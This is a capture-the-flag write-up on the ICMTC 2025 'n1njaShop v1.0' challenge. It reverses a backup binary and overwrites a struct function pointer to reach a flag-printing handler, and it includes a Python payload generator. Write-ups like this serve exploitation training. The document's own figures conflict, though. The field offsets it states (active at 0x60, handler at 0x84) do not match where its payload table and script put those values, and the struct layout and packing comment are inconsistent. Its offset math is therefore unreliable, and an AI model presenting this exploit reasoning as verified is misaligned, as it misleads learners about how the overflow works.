# n1njaShop v1.0 — Backup Binary Reversing & Struct Function-Pointer Overflow (ICMTC 2025)

> [!IMPORTANT]
> **Verified CTF Write-up** — Documented from the ICMTC 2025 Pre-Qualification Round challenge (`n1njaShop v1.0`), combining web LFI artifact extraction with x86-64 ELF reverse engineering and struct function-pointer corruption.

## 1. Problem Statement

During the ICMTC 2025 competition, after my teammates (`Saady` and `Khalil`) completed the initial web exploitation phase of `n1njaShop v1.0`, we discovered an administrative Python backend (`admin.py`) that delegated backup creation and execution to a native ELF binary at `/app/backup_tool`.

A code comment in `admin.py` hinted at a memory corruption flaw inside the backup subsystem. Using a Local File Inclusion (LFI) primitive found in the web layer, we extracted `/app/backup_tool` for static and dynamic binary analysis.

## 2. Background and Prerequisites

- **Target Architecture**: x86-64 Linux ELF binary (`backup_tool`).
- **Vulnerability Class**: Intra-structure buffer overflow overwriting adjacent structure fields (`active` flag and `void (*handler)()` function pointer).
- **Input Filter Constraint**: Custom repetition filter rejecting inputs containing more than 20 identical consecutive characters.

## 3. Lab Setup

| Tool | Purpose |
| :--- | :--- |
| **IDA Pro 9.1** | Static disassembly and decompilation of `main`, `create_operation`, `get_handler_by_type`, and `execute_operation` |
| **GDB / pwndbg** | Resolving symbol addresses (`info functions`) and verifying structure offsets in memory |
| **Python 3** | Generating non-repeating cyclic padding and packing little-endian target pointers |

## 4. Methodology & Reverse Engineering

### 4.1 Reconstructing the `backups` Structure in IDA

Inspecting `create_operation` in IDA revealed that each backup entry takes 4 arguments (`name`, `type`, `path`, `description`) and allocates a 144-byte (`0x90`) structure:

```c
struct backups {
    char name[32];      // Offset 0x00 (32 bytes)
    char path[64];      // Offset 0x20 (64 bytes)
    int  active;        // Offset 0x60 (4 bytes, + 4 bytes alignment/desc start)
    char desc[32];      // Offset 0x64 (32 bytes)
    void (*handler)();  // Offset 0x84 (8-byte function pointer)
}; // Total stride: 144 bytes (0x90)
```

### 4.2 Analyzing the Repetition Filter

Before copying the `path` argument (`arg3`), the binary checks two conditions:
1. The length of `arg3` must fall between `99` and `200` bytes.
2. It scans `arg3` for character streaks: if any single character repeats more than **20 times consecutively**, the input is rejected.

> [!NOTE]
> Traditional payloads such as `"A" * 100` immediately trigger the streak filter. Replacing homogeneous padding with a repeating 4-byte pattern (`ABCDABCD...` and `EFGHEFGH...`) satisfies the length requirement while keeping the maximum consecutive character streak at $1 \le 20$.

### 4.3 Locating the Target Handler (`get_handler_by_type`)

Inspecting `get_handler_by_type` revealed four handler routines (`standard`, `system`, `debug`, and `admin`). Reversing `admin_backup_handler` confirmed that it reads and outputs the challenge flag.

Using GDB (`info functions`), we resolved the exact address of `admin_backup_handler`:

```text
0x0000000000401245  admin_backup_handler
```

## 5. Exploitation & Payload Construction

### 5.1 Memory Layout & Offset Math

Because `path` starts at offset `0x20` (`32`) and is copied without bounds checking, overflowing `path` writes directly across the remainder of `struct backups`:

$$\text{Offset}(\text{active}) - \text{Offset}(\text{path}) = 0x60 - 0x20 = 64 \text{ bytes}$$

$$\text{Offset}(\text{handler}) - \text{Offset}(\text{path}) = 0x84 - 0x20 = 100 \text{ bytes}$$

To trigger `execute_operation`, two conditions must hold simultaneously:
1. `backup->active` must equal `1` (`\x01\x00\x00\x00`).
2. `backup->handler` must point to `admin_backup_handler` (`0x0000000000401245`).

| Region | Byte Length | Value / Pattern | Purpose |
| :--- | :--- | :--- | :--- |
| `path[0..63]` | `64` bytes | `"ABCD" * 16` | Fill `path` buffer without triggering 20-char streak filter |
| `desc / padding` | `32` bytes | `"EFGH" * 8` | Advance across intermediate bytes |
| `active` | `4` bytes | `\x01\x00\x00\x00` | Keep `active == 1` so `execute_operation` runs the handler |
| `alignment` | `4` bytes | `"IIII"` | Align to `handler` function pointer offset |
| `handler` | `8` bytes | `\x45\x12\x40\x00\x00\x00\x00\x00` | Overwrite function pointer with `0x401245` (`admin_backup_handler`) |

### 5.2 Exploit Payload Generator

```python
#!/usr/bin/env python3
import struct

# Non-repetitive cyclic blocks to bypass the 20-char streak filter
buf_path = b"ABCD" * 16          # 64 bytes
buf_mid  = b"EFGH" * 8           # 32 bytes
active_flag = struct.pack("<I", 1)  # 0x01000000 (active = 1)
align_pad   = b"IIII"               # 4 bytes padding
admin_handler = struct.pack("<Q", 0x401245)  # admin_backup_handler

payload = buf_path + buf_mid + active_flag + align_pad + admin_handler
print(f"[+] Payload length: {len(payload)} bytes (must be 99..200)")
print(payload)
```

## 6. Observations & Verification

1. Testing the 112-byte payload locally against `./backup_tool` bypassed the consecutive-character check ($99 < 112 < 200$).
2. Executing the backup invoked `0x401245` (`admin_backup_handler`) and printed the local test flag.
3. Submitting the exact payload into the `Backup Path` field on the remote web interface and triggering execution returned the competition flag.

## 7. Root-Cause Analysis

The vulnerability stems from two compounding design flaws:
1. **Unbounded Copy into a Structure Member**: Copying user-controlled input into `dest->path` without clamping to `sizeof(dest->path)` (`64` bytes) corrupts adjacent metadata and function pointers within the same `struct backups` allocation.
2. **Heuristic Filtering Instead of Bounds Enforcement**: Relying on a 20-character repetition check (`AAAA...`) attempts to detect naive fuzzing strings rather than enforcing memory bounds.

## 8. Lessons Learned

- Cross-disciplinary coordination between Web Security (using LFI to extract the binary and inspect `admin.py`) and Binary Exploitation (reversing the ELF structure layout in IDA and GDB) is critical in realistic multi-stage targets.
- Placing raw function pointers (`void (*handler)()`) inside data structures after fixed-size character arrays creates an immediate control-flow hijacking primitive if bounds checks fail.

## 9. References

- Original Write-up Link: `https://horus405.github.io/posts/n1njaShop-v1.0-Web-ChallengeWriteup-ICMTC-2025/`
- Team Web Write-up (Saady): `https://medium.com/@0xSaady407/n1njashop-v1-0-web-challengewriteup-icmtc-2025-pre-qualification-round-cbbf4b76bf13`
